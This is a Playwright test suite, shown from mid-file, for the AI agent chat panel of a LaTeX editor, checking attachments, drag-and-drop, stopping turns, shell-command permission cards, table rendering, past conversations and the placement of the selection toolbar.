    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8DwHwAFAAH/q842iQAAAABJRU5ErkJggg==",
    "base64",
  );
  await tab.setInputFiles("#nx-attach", {
    name: "table.png", mimeType: "image/png", buffer: png,
  });

  // The chip says what is going with the question, with a thumbnail,
  // because an image attached by accident to a question about something
  // else is worse than no attachment and seeing it is the only way to
  // notice.
  const chips = tab.getByTestId("attachments");
  await expect(chips).toBeVisible({ timeout: 20_000 });
  await expect(chips).toContainText("table.png");
  await expect(chips.locator("img")).toBeVisible();
  // Drawn, not only laid out: a thumbnail the content policy refused is a
  // visible box with a broken-image glyph and no pixels.
  await expect
    .poll(() => chips.locator("img").evaluate((img: HTMLImageElement) => img.complete && img.naturalWidth))
    .toBeGreaterThan(0);

  await chips.getByRole("button", { name: /Take table.png off/ }).click();
  await expect(tab.getByTestId("attachments")).toHaveCount(0);
});

test("the question reads as what was typed, not as a list of paths", async ({
  tab,
}) => {
  const png = Buffer.from(
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8DwHwAFAAH/q842iQAAAABJRU5ErkJggg==",
    "base64",
  );
  await tab.setInputFiles("#nx-attach", {
    name: "scan.png", mimeType: "image/png", buffer: png,
  });
  await expect(tab.getByTestId("attachments")).toBeVisible({ timeout: 20_000 });

  await ask(tab, "reply", "What is wrong with this?");
  // What was typed, and nothing about where the bytes went: the paths are
  // named to the model in the same preamble the selection uses, which the
  // panel deliberately does not show.
  await expect(tab.getByText("What is wrong with this?")).toBeVisible();
  await expect(tab.getByText(".nexttex/attachments")).toHaveCount(0);
  // And the chips are gone, because they went with it.
  await expect(tab.getByTestId("attachments")).toHaveCount(0);
});

function wordFile(text: string): Buffer {
  return zip({
    "word/document.xml":
      '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
      + `<w:body><w:p><w:r><w:t>${text}</w:t></w:r></w:p></w:body></w:document>`,
  });
}

test("documents, code and pictures go with a question, and the agent is told how to read each", async ({
  tab,
}) => {
  // Picked through the paper clip: a Word file, a script and a TIFF. The
  // chips show the tree's glyph for each, since none is a picture the
  // browser draws.
  await tab.setInputFiles("#nx-attach", [
    { name: "reviewer-notes.docx", mimeType: "application/vnd.openxmlformats-officedocument.wordprocessingml.document", buffer: wordFile("Cite Schuurman for the assignment.") },
    { name: "fit.py", mimeType: "text/x-python", buffer: Buffer.from("print('decay')\n") },
    { name: "scan.tif", mimeType: "image/tiff", buffer: Buffer.from("II*\u0000") },
  ]);
  const chips = tab.getByTestId("attachments");
  await expect(chips.getByTestId("attachment")).toHaveCount(3, { timeout: 20_000 });
  await expect(chips).toContainText("reviewer-notes.docx");
  await expect(chips.locator("img")).toHaveCount(0);
  await expect(chips.locator(".nx-attachment-glyph")).toHaveCount(3);

  // Dropped from the desktop: a Markdown file, and an archive that cannot
  // go, which is named in a notice rather than vanishing.
  const dropped = await tab.evaluateHandle(() => {
    const data = new DataTransfer();
    data.items.add(new File(["# Plan"], "plan.md", { type: "" }));
    data.items.add(new File(["PK"], "everything.zip", { type: "application/zip" }));
    return data;
  });
  await tab.dispatchEvent("[data-testid=composer]", "drop", { dataTransfer: dropped });
  await expect(chips.getByTestId("attachment")).toHaveCount(4, { timeout: 20_000 });
  await expect(tab.getByText(/everything\.zip cannot go with a question/)).toBeVisible();

  await ask(tab, "context", "Do the notes agree with the fit?");
  // What the agent was given ahead of the question, said back by the
  // scripted agent: each file, and for the Word file the text beside it.
  await expect(tab.getByText(/The writer attached 4 files/)).toBeVisible({ timeout: 20_000 });
  await expect(tab.getByText(/reviewer-notes\.docx, a Word document; its text is in/)).toBeVisible();
  await expect(tab.getByText(/scan\.tif, a picture/)).toBeVisible();
  await expect(tab.getByTestId("attachments")).toHaveCount(0);
});

test("a file dragged from the tree is pointed to, and the composer lights while it is over", async ({
  tab,
}) => {
  const composer = tab.getByTestId("composer");
  const row = tab.getByRole("treeitem", { name: /main\.tex/ }).first();
  await expect(row).toBeVisible({ timeout: 20_000 });
  // Lit while the drag is over it, with the box saying what a drop does.
  const carrying = await tab.evaluateHandle(() => {
    const data = new DataTransfer();
    data.setData("application/x-nexttex-path", "main.tex");
    return data;
  });
  await tab.dispatchEvent("[data-testid=composer]", "dragenter", { dataTransfer: carrying });
  await expect(composer).toHaveAttribute("data-dropping", "true");
  await expect(tab.locator(".nx-composer-box")).toHaveAttribute("placeholder", "Drop to send it with your question");
  await tab.dispatchEvent("[data-testid=composer]", "dragleave", { dataTransfer: carrying });
  await expect(composer).not.toHaveAttribute("data-dropping", "true");

  // A real drag of the row onto the composer.
  await row.dragTo(composer);
  const chip = tab.getByTestId("attachment");
  await expect(chip).toHaveCount(1, { timeout: 10_000 });
  await expect(chip).toHaveAttribute("data-from", "project");
  await expect(chip).toContainText("main.tex");
  // The row stayed where it was: a drop on the composer is not a move.
  await expect(row).toBeVisible();
  await expect(composer).not.toHaveAttribute("data-dropping", "true");

  await ask(tab, "context", "What does this file set up?");
  await expect(tab.getByText(/The writer points you to a file in the project/)).toBeVisible({
    timeout: 20_000,
  });
  await expect(tab.getByRole("listitem").filter({ hasText: /^main\.tex$/ })).toBeVisible();
});

test("a turn nobody here asked for is shown as it happens, and a question typed meanwhile waits", async ({
  tab,
}) => {
  // Reported by another Claude session: a reply to a message from another
  // session appeared only when the writer next typed. The scripted agent
  // begins a turn on its own after the asked one ends, as the CLI does
  // for a cross-session message.
  await ask(tab, "inject", "Ask the uracil session for the lifetimes.");
  await expect(tab.getByText("Asked it. I will pass the lifetimes on when they come.")).toBeVisible({
    timeout: 20_000,
  });
  // While it runs the line is neutral, as with the real CLI, which names
  // where a turn came from only on its result; Stop is there as for any
  // turn.
  const line = tab.getByTestId("injected");
  await expect(line).toBeVisible({ timeout: 10_000 });
  await expect(line).toContainText("A message arrived");
  await expect(tab.getByTestId("stop")).toBeVisible();

  // Typed while that turn runs: held, and sent when it ends.
  const composer = tab.locator("textarea");
  await composer.fill("#script:reply\nWhat does a label do?");
  await tab.getByRole("button", { name: "Send" }).click();
  await expect(tab.getByText(/The uracil session has the lifetimes/)).toBeVisible({ timeout: 20_000 });
  // At its end the line takes where it came from.
  await expect(line).toContainText("A message from nx-tera-uracil", { timeout: 10_000 });
  await expect(tab.getByText(/A label attaches a name/)).toBeVisible({ timeout: 20_000 });

  // The message is folded under the line and opens.
  await line.getByRole("button").click();
  await expect(tab.getByTestId("injected-text")).toContainText("182 fs in hexane");

  // And the record keeps it as the same line, not as an empty question.
  await tab.reload();
  await expect(tab.getByTestId("injected")).toHaveCount(1, { timeout: 30_000 });
  await expect(tab.getByTestId("injected")).toContainText("A message from nx-tera-uracil");
});

test("escape stops a turn before it closes the panel", async ({ tab }) => {
  // Stop is the writer's one escape hatch from a turn doing the wrong
  // thing, and it was a `t-micro` text button in a 32px header that can be
  // folded away entirely. Escape is where a hand already goes.
  await ask(tab, "slow", "The long one.");
  await expect(tab.getByTestId("stop")).toBeVisible({ timeout: 20_000 });

  await tab.locator("textarea").press("Escape");
  // Stopped, and the panel is still open, because the transcript of what
  // the turn got to before it was stopped is the thing being read next.
  await expect(tab.getByTestId("stop")).toBeHidden({ timeout: 20_000 });
  await expect(tab.getByTestId("chat-panel")).toBeVisible();

  // And with nothing running, the same key closes it, which is what it
  // always did.
  await tab.locator("textarea").press("Escape");
  await expect(tab.getByTestId("chat-panel")).toBeHidden();
});

test("a stopped turn says it was stopped, and still does after a reload", async ({ tab }) => {
  // Found pressing Stop against the real CLI: the reply ended at "an
  // alphabet of two d" with nothing to say it was cut off, so it read as
  // Claude's whole answer.
  await ask(tab, "slow", "The long one.");
  await expect(tab.getByTestId("stop")).toBeVisible({ timeout: 20_000 });
  await tab.getByTestId("stop").click();
  const panel = tab.getByTestId("chat-panel");
  await expect(panel.getByText("Stopped.", { exact: true })).toBeVisible({ timeout: 20_000 });
  await tab.reload();
  await expect(tab.getByTestId("chat-panel").getByText("Stopped.", { exact: true })).toBeVisible({
    timeout: 20_000,
  });
});

test("a question after Stop is answered in its own turn", async ({ tab }) => {
  // Reported from a writing session: after Stop, every reply arrived one
  // question late, because the server cancelled its reader before the CLI
  // had sent the stopped turn's result, and the next question ended at
  // that stale result three milliseconds in.  The server now lets the
  // stopped turn end itself.  The scripted agent has no SDK buffer, so
  // what this checks is the panel's side of the contract: the turn after
  // a Stop runs, shows working, and carries its own answer.
  await ask(tab, "slow", "The long one.");
  await expect(tab.getByTestId("stop")).toBeVisible({ timeout: 20_000 });
  await tab.getByTestId("stop").click();
  await expect(tab.getByTestId("stop")).toBeHidden({ timeout: 20_000 });

  await ask(tab, "reply", "What does a label do?");
  await expect(tab.getByText(/A label attaches a name/)).toBeVisible({
    timeout: 20_000,
  });
  await expect(tab.getByTestId("stop")).toBeHidden({ timeout: 20_000 });
});

test("a command is not said to have run while its card is still asking", async ({
  tab,
}) => {
  // R-108. Every verb in the panel's table is past tense and the tool row
  // is drawn when the call arrives, not when it is permitted, so `Ran echo
  // hello-from-the-script` sat above a card headed "Run a shell command".
  // If the writer said no, the transcript kept both rows: Ran, then Denied,
  // the same command twice, nothing having run.
  await ask(tab, "permission", "Run the command.");
  const card = tab.locator(".permission-card");
  await card.waitFor({ timeout: 20_000 });

  const panel = tab.locator('[data-testid="chat"]');
  const asking = await panel.innerText();
  expect(asking).not.toContain("Ran echo hello-from-the-script");
  // The card is the whole account while it asks: the command once, on it.
  expect(asking.split("echo hello-from-the-script").length - 1).toBe(1);

  await card.getByRole("button", { name: /^Deny/ }).click();
  await expect(card).toHaveCount(0, { timeout: 10_000 });

  const after = await panel.innerText();
  expect(after, "a denied command is recorded as having run").not.toContain(
    "Ran echo hello-from-the-script",
  );
  expect(after).toContain("Did not run");
  // And it appears once, not once for the call and once for the answer.
  expect(after.split("echo hello-from-the-script").length - 1).toBe(1);
});

test("both remembering answers say what they would remember", async ({ tab }) => {
  // R-115. "Allow always" had a line that appeared on hover saying what
  // the rule covers. "For this conversation" is the answer next to it,
  // remembers the same rule for a shorter time, and had nothing: the one
  // of the two whose scope is not in its own label was the one that would
  // not say. The difference between the two is the whole reason there are
  // two of them, so it is what the line has to draw.
  await ask(tab, "permission", "Run something.");
  const always = tab.getByTestId("always");
  await expect(always).toBeVisible({ timeout: 20_000 });
  await tab.waitForTimeout(500);
  const line = tab.getByTestId("scope-line");

  await always.hover();
  await expect(line).toHaveCSS("opacity", "1");
  await expect(line).toContainText("Remembers:");
  // And in English rather than in the protocol's vocabulary (R-112): the
  // rule on the wire is `Bash:echo`.
  await expect(line).toContainText("shell commands starting with echo");

  await tab.getByTestId("conversation").hover();
  await expect(line).toHaveCSS("opacity", "1");
  await expect(line).toContainText("Until this conversation is cleared:");

  await tab.getByTestId("deny").hover();
  await expect(line).toHaveCSS("opacity", "0");
  await tab.getByTestId("deny").click();
});

test("the answer that keeps the conversation is the emphasised one", async ({
  tab,
}) => {
  // R-114. `Start new` was the ghost-button at --ink and `Keep this one`
  // was quiet at --ink-3, which is the ink section 19 of the design
  // document gives to `\include` rows that cannot be chosen. So the app
  // drew the answer it recommends in the colour it uses for things you
  // cannot pick, on the one confirmation that ends a conversation.
  await tab.getByTestId("clear-chat").click();
  const keep = tab.getByTestId("clear-keep");
  const start = tab.getByTestId("clear-confirm");
  await expect(keep).toBeVisible();

  // Focus goes to the safe half, because the default answer is no.
  await expect(keep).toBeFocused();

  // And the weight is on it: the ghost-button draws at --ink, the quiet
  // one at --ink-3, so the two inks tell which is which without naming a
  // class.
  const inks = await tab.evaluate(() => {
    const of = (id: string) =>
      getComputedStyle(
        document.querySelector(`[data-testid="${id}"]`) as HTMLElement,
      ).color;
    return { keep: of("clear-keep"), start: of("clear-confirm") };
  });
  expect(inks.keep).not.toBe(inks.start);

  await keep.click();
  await expect(keep).toHaveCount(0);
});

test("the permission menu marks its position the way the model menu does", async ({
  tab,
}) => {
  // Two popovers a centimetre apart on the same strip. The model one marks
  // the current choice with a four-pixel dot; this one marked it with a
  // background fill alone, so the same question was answered two different
  // ways and a reader had to learn the second one rather than read it.
  await tab.getByTestId("model-open").click();
  await expect(tab.getByTestId("mode-menu")).toBeVisible();

  // The mark is the kit's: a ring on every choice, drawn by a ::before,
  // and filled in the hint on the chosen one (Q-059, as the direction page
  // draws it), so it is read from the pseudo-element's inset shadow.
  const ring = async (option: string) => {
    const item = tab.getByTestId(`mode-${option}`);
    return item.evaluate((node) => getComputedStyle(node, "::before").boxShadow);
  };

  // "ask" is where a project starts: filled, and the others rings alike.
  const chosen = await ring("ask");
  const open = await ring("project");
  expect(open).toContain("inset");
  expect(chosen).not.toBe(open);
  expect(await ring("all")).toBe(open);

  // And it follows the choice.
  await tab.getByTestId("mode-project").click();
  await tab.getByTestId("model-open").click();
  expect(await ring("project")).toBe(chosen);
  expect(await ring("ask")).toBe(open);
});

test("a code block in an answer can be copied", async ({ tab, context }) => {
  // R-090. A code block was a bare <pre>: what an agent writes in one is
  // usually meant to be taken somewhere, and selecting it by hand was the
  // only way.
  await context.grantPermissions(["clipboard-read", "clipboard-write"]);
  await ask(tab, "code", "What package do I need?");
  await expect(tab.getByText(/usepackage\{siunitx\}/)).toBeVisible({
    timeout: 20_000,
  });
  const copy = tab.getByTestId("code-copy").first();
  await tab.locator("pre", { hasText: "siunitx" }).hover();
  await copy.click();
  await expect(copy).toHaveText("Copied");
  const pasted = await tab.evaluate(() => navigator.clipboard.readText());
  expect(pasted).toContain("\\usepackage{siunitx}");
});

test("a table in an answer is drawn as a table, and a wide one scrolls in its own box", async ({
  tab,
}) => {
  // The agent often answers with a pipe table, and the column showed it
  // as lines of pipes and dashes: the parser knew no tables.
  await ask(tab, "table", "Put the three fits side by side.");
  const tables = tab.getByTestId("prose-table");
  await expect(tables).toHaveCount(2, { timeout: 20_000 });

  const fits = tables.first();
  await expect(fits.locator("th")).toHaveText(["Solvent", "ε", "τ₁ (fs)", "τ₂ (ps)"]);
  await expect(fits.locator("tbody tr")).toHaveCount(3);
  // Inline Markdown inside a cell, and the colons' alignment.
  await expect(fits.locator("td strong")).toHaveText("158");
  const side = (cell: string) =>
    fits.locator("td", { hasText: cell }).evaluate((el) => getComputedStyle(el).textAlign);
  expect(await side("Hexane")).toBe("left");
  expect(await side("12.4")).toBe("right");
  // The sentence written straight above the header stayed a sentence.
  await expect(tab.getByText("The lifetimes by solvent, from the three fits:")).toBeVisible();
  await expect(tab.getByText(/\|---/)).toHaveCount(0);

  // Six columns do not fit the column: the table scrolls, and the reply
  // around it keeps the column's width.
  const wide = tables.nth(1);
  const box = await wide.evaluate((el) => ({ scroll: el.scrollWidth, client: el.clientWidth }));
  expect(box.scroll).toBeGreaterThan(box.client);
  // And its short cells keep their line, rather than "Figure" over "1"
  // and a path broken at every hyphen: one row is one line of 20 px.
  const row = await wide.locator("tbody tr").first().evaluate((el) => el.getBoundingClientRect().height);
  expect(row).toBeLessThan(40);
  // A sentence in a cell wraps, but no narrower than 12 rem.
  const sentence = await wide
    .locator("td", { hasText: "Low resolution" })
    .evaluate((el) => el.getBoundingClientRect().width);
  expect(sentence).toBeGreaterThanOrEqual(192);
  const stream = tab.getByTestId("chat-stream");
  const spill = await stream.evaluate((el) => el.scrollWidth - el.clientWidth);
  expect(spill).toBeLessThanOrEqual(0);
});

test("a conversation that was filed away can be read, and not acted on", async ({
  tab,
}) => {
  // R-090. "New conversation" filed the old one away under a timestamp and
  // nothing listed them, so a past conversation was reachable only by
  // finding the file on disk.
  await ask(tab, "reply", "What does a label do?");
  await expect(tab.getByText(/A label attaches a name/)).toBeVisible({
    timeout: 20_000,
  });
  await tab.getByTestId("clear-chat").click();
  await tab.getByTestId("clear-confirm").click();
  await expect(tab.getByText(/A label attaches a name/)).toBeHidden();

  await tab.getByTestId("past-open").click();
  const entry = tab.getByTestId("past-conversation").first();
  await expect(entry).toBeVisible({ timeout: 10_000 });
  // Titled by the question, because fifty timestamps is not a list.
  await expect(entry).toContainText("What does a label do?");
  await entry.click();
  const items = tab.getByTestId("past-items");
  await expect(items).toContainText("What does a label do?");
  await expect(items).toContainText(/A label attaches a name/);
  // A record, not a control: nothing in a past conversation can undo an
  // edit or answer a card the agent is no longer waiting on.
  await expect(items.getByRole("button", { name: /undo|allow|deny/i })).toHaveCount(0);

  // Back, twice, and the live conversation is where it was: empty.
  await tab.getByTestId("past-back").click();
  await tab.getByTestId("past-back").click();
  await expect(tab.getByTestId("past-conversations")).toHaveCount(0);
  await expect(tab.getByRole("button", { name: /sample of your writing/ })).toBeVisible();
  await expect(tab.getByText(/A label attaches a name/)).toBeHidden();
});

test("the agent can turn the preview to a page", async ({ tab }) => {
  // `goto` moved the editor and nothing moved the preview, so an agent
  // reviewing a long document could name a page and not show it.  The
  // template builds to more than one page; the scripted stand-in asks for
  // the second, and the pane's page control is what says it got there.
  await expect(tab.locator("canvas").first()).toBeVisible({ timeout: 45_000 });
  const pageBox = tab.getByTestId("page-number");
  await expect.poll(async () => Number(await pageBox.getAttribute("max")), { timeout: 45_000 })
    .toBeGreaterThan(1);
  await expect(pageBox).toHaveValue("1");

  await ask(tab, "show-page", "Show me the table.");
  await expect(tab.getByText(/here it is/)).toBeVisible({ timeout: 20_000 });
  await expect(pageBox).toHaveValue("2", { timeout: 20_000 });
  // And the record says what the tool did, in words.
  await expect(tab.getByText("Turned the preview to a page")).toBeVisible();
});

test("a distillation the agent writes clears the read-these-now marker", async ({ tab, project }) => {
  // The summary lands under .nexttex/, which the watcher ignores by design,
  // so nothing told the panel and the marker stayed as it had been
  // computed when the panel last looked.  A voice document uploaded
  // through the panel's own route makes the marker appear; the scripted
  // agent then writes the summary the way a real distillation does.
  await tab.getByRole("button", { name: /What .* reads/ }).click();
  await tab.evaluate(async (projectId) => {
    const form = new FormData();
    form.append("kind", "voice");
    form.append("note", "");
    form.append("files", new File(["I write in short sentences."], "voice.txt", { type: "text/plain" }));
    const answer = await fetch(`/api/projects/${projectId}/context`, { method: "POST", body: form });
    if (!answer.ok) throw new Error(`upload refused: ${answer.status}`);
  }, project.id);
  await expect(tab.getByRole("button", { name: "Read these now" })).toBeVisible({ timeout: 15_000 });

  // The view gives way to the conversation for the asking, and is opened
  // again to read the marker.
  await tab.getByTestId("reads-back").click();
  await ask(tab, "distill", "Read the voice sample.");
  await expect(tab.getByText(/written up what I found/)).toBeVisible({ timeout: 20_000 });
  await tab.getByRole("button", { name: /What .* reads/ }).click();
  await expect(tab.getByTestId("context-panel")).toBeVisible();
  await expect(tab.getByRole("button", { name: "Read these now" })).toHaveCount(0, { timeout: 15_000 });
});

/** The row covers no selected text, wherever the selection is.
 *
 *  The oracle is the `.cm-line` element under the selection, which is the
 *  whole logical line however many rows it wraps to, rather than the
 *  selection's own highlight, which is one visual row: the row was clear
 *  of the highlight and on the paragraph it belonged to. */
async function selectedLineBlocks(tab: Page): Promise<{ first: DOMRect; last: DOMRect }> {
  return tab.evaluate(() => {
    const marks = [...document.querySelectorAll(".cm-selectionBackground")]
      .map((el) => el.getBoundingClientRect())
      .filter((b) => b.height > 0);
    const lines = [...document.querySelectorAll(".cm-line")]
      .map((el) => el.getBoundingClientRect())
      .filter((line) => marks.some((m) => m.bottom > line.top + 1 && m.top < line.bottom - 1));
    lines.sort((a, b) => a.top - b.top);
    return { first: lines[0].toJSON(), last: lines[lines.length - 1].toJSON() };
  });
}

/** True when the row's box covers none of the selected lines. */
async function rowClearsSelection(tab: Page): Promise<boolean> {
  const box = (await tab.getByTestId("selection-actions").boundingBox())!;
  const { first, last } = await selectedLineBlocks(tab);
  return box.y + box.height <= first.top + 0.5 || box.y >= last.bottom - 0.5;
}

/** A document with a paragraph that wraps and enough below it to scroll.
 *  Put in with one input event rather than typed, since it is long. */
async function seedWrapped(
  tab: Page,
  app: Instance,
  project: { id: string },
): Promise<void> {
  const sentence =
    "Computational chemist finishing a doctorate who maps reaction pathways, barriers and transition states with multireference and density functional methods and tests them against time resolved experiments from two collaborating laboratories. ";
  const text = [
    "\\section{Summary}",
    "",
    `First paragraph. ${sentence.repeat(3)}`,
    ...Array.from({ length: 30 }, (_, i) => `Line ${i + 4} of the filler.`),
    "",
    `Second paragraph. ${sentence.repeat(3)}`,
    ...Array.from({ length: 170 }, (_, i) => `Line ${i + 36} of the filler.`),
  ].join("\n");
  await tab.locator(".cm-content").click();
  await tab.keyboard.press("Control+a");
  await tab.keyboard.insertText(text);
  await landed(app, project, "Line 205 of the filler.");
  await tab.keyboard.press("Control+Home");
}

/** Drag across the third visual row of the paragraph that starts with
 *  `opening`, which is how the writer who reported it selects. */
async function dragAcrossThirdRow(tab: Page, opening: string): Promise<void> {
  const line = tab.locator(".cm-line", { hasText: opening });
  await line.scrollIntoViewIfNeeded();
  const block = (await line.boundingBox())!;
  const rowHeight = await tab.evaluate(
    () => parseFloat(getComputedStyle(document.querySelector(".cm-line")!).lineHeight),
  );
  const y = block.y + rowHeight * 2.5;
  await tab.mouse.move(block.x + 12, y);
  await tab.mouse.down();
  await tab.mouse.move(block.x + 200, y, { steps: 6 });
  await tab.mouse.move(block.x + 360, y, { steps: 6 });
  await tab.mouse.up();
}

test("the verb row sits above the selection, not on its first line", async ({ tab }) => {
  // The row was placed thirty pixels above the first selected line and it
  // is taller than that, so its bottom edge sat on the line it was meant
  // to clear.
  const content = tab.locator(".cm-editor .cm-content");
  await content.click();
  await tab.keyboard.press("Control+Home");
  for (let i = 0; i < 6; i += 1) await tab.keyboard.press("ArrowDown");
  await tab.keyboard.press("Home");
  await tab.keyboard.press("Shift+End");
  await tab.keyboard.press("Shift+ArrowDown");
  const row = tab.getByTestId("selection-actions");
  await expect(row).toBeVisible({ timeout: 10_000 });
  await expect.poll(async () => {
    const box = (await row.boundingBox())!;
    const { first } = await selectedLineBlocks(tab);
    return box.y + box.height <= first.top + 0.5;
  }, { timeout: 5_000 }).toBe(true);
});

test("a selection that starts at the top of the view gets its row below, not over it", async ({ tab }) => {
  // The clamp used to hold the row at the top of the pane, which is over
  // the first selected line whenever the selection starts where the view
  // starts: the case the writer reported.
  const content = tab.locator(".cm-editor .cm-content");
  await content.click();
  await tab.keyboard.press("Control+Home");
  await tab.keyboard.press("Shift+ArrowDown");
  await tab.keyboard.press("Shift+ArrowDown");
  await tab.keyboard.press("Shift+End");
  const row = tab.getByTestId("selection-actions");
  await expect(row).toBeVisible({ timeout: 10_000 });
  await expect.poll(() => rowClearsSelection(tab), { timeout: 5_000 }).toBe(true);
});

test("a selection inside a wrapped paragraph gets its row clear of the whole paragraph", async ({
  app, project, tab,
}) => {
  // Anchored on the first selected character, the row went "above the
  // first selected line" in the visual sense: on a paragraph wrapped over
  // four rows, a selection on the third row put it over the second, which
  // is the same line and the text the row is about.  The writer selected
  // inside a summary paragraph and got the row on top of it.
  await seedWrapped(tab, app, project);
  await tab.keyboard.press("ArrowDown");
  await tab.keyboard.press("ArrowDown");
  // Down again moves by visual row inside the wrapped line, keeping the
  // column, so the caret is at the start of the third row.
  await tab.keyboard.press("ArrowDown");
  await tab.keyboard.press("ArrowDown");
  await tab.keyboard.press("Shift+End");
  const row = tab.getByTestId("selection-actions");
  await expect(row).toBeVisible({ timeout: 10_000 });
  await expect(row).toContainText("Line 3");
  // The selection really is inside the paragraph, rows below its first.
  const { first } = await selectedLineBlocks(tab);
  expect(first.height).toBeGreaterThan(60);
  const markTop = await tab.evaluate(() =>
    Math.min(...[...document.querySelectorAll(".cm-selectionBackground")]
      .map((el) => el.getBoundingClientRect())
      .filter((b) => b.height > 0)
      .map((b) => b.top)),
  );
  expect(markTop).toBeGreaterThan(first.top + 30);
  await expect.poll(() => rowClearsSelection(tab), { timeout: 5_000 }).toBe(true);
});

test("a selection dragged with the mouse inside a wrapped paragraph gets the same clearance", async ({
  app, project, tab,
}) => {
  await seedWrapped(tab, app, project);
  await dragAcrossThirdRow(tab, "First paragraph.");
  const row = tab.getByTestId("selection-actions");
  await expect(row).toBeVisible({ timeout: 10_000 });
  await expect(row).toContainText("Line 3");
  await expect.poll(() => rowClearsSelection(tab), { timeout: 5_000 }).toBe(true);
});

test("the verb row follows the page when it scrolls", async ({ app, project, tab }) => {
  // It stayed where it was placed while the text scrolled underneath,
  // which put it over the selection it had been placed to avoid.
  await seedWrapped(tab, app, project);
  await dragAcrossThirdRow(tab, "Second paragraph.");
  const row = tab.getByTestId("selection-actions");
  await expect(row).toBeVisible({ timeout: 10_000 });
  await expect.poll(() => rowClearsSelection(tab), { timeout: 5_000 }).toBe(true);
  const before = (await row.boundingBox())!;
  const blockBefore = (await selectedLineBlocks(tab)).first;
  // The scroller, not the content: the content is the whole document and
  // its centre is well below the screen.
  const scroller = (await tab.locator(".cm-scroller").boundingBox())!;
  await tab.mouse.move(scroller.x + scroller.width / 2, scroller.y + scroller.height / 2);
  await tab.mouse.wheel(0, 60);
  await expect.poll(async () => (await selectedLineBlocks(tab)).first.top, { timeout: 5_000 })
    .not.toBe(blockBefore.top);
  const blockAfter = (await selectedLineBlocks(tab)).first;
  await expect.poll(async () => {
    const after = (await row.boundingBox())!;
    return Math.abs((after.y - before.y) - (blockAfter.top - blockBefore.top)) <= 1;
  }, { timeout: 5_000 }).toBe(true);
  expect(await rowClearsSelection(tab)).toBe(true);
});

test("selecting the whole of a long file still shows a verb row", async ({ app, project, tab }) => {
  // The end of the selection is beyond what the editor has drawn, so it
  // has no glyph to measure; the line block always exists, and the row
  // sits at the foot of the pane, the one place with no clear ground.
  await seedWrapped(tab, app, project);
  await tab.keyboard.press("Control+a");
  const row = tab.getByTestId("selection-actions");
  await expect(row).toBeVisible({ timeout: 10_000 });
  await expect(row).toContainText("Lines 1 to 205");
});

test("the last position's description says what ChatGPT and a local model still refuse", async ({
  tab,
}) => {
  // Q-004: the position means one thing under Claude and a safer thing
  // under the other providers, and nothing said so.
  await tab.getByTestId("model-open").click();
  await expect(tab.getByTestId("mode-all")).toContainText(
    "With ChatGPT or a local model, a write outside this project is still refused.",
  );
});
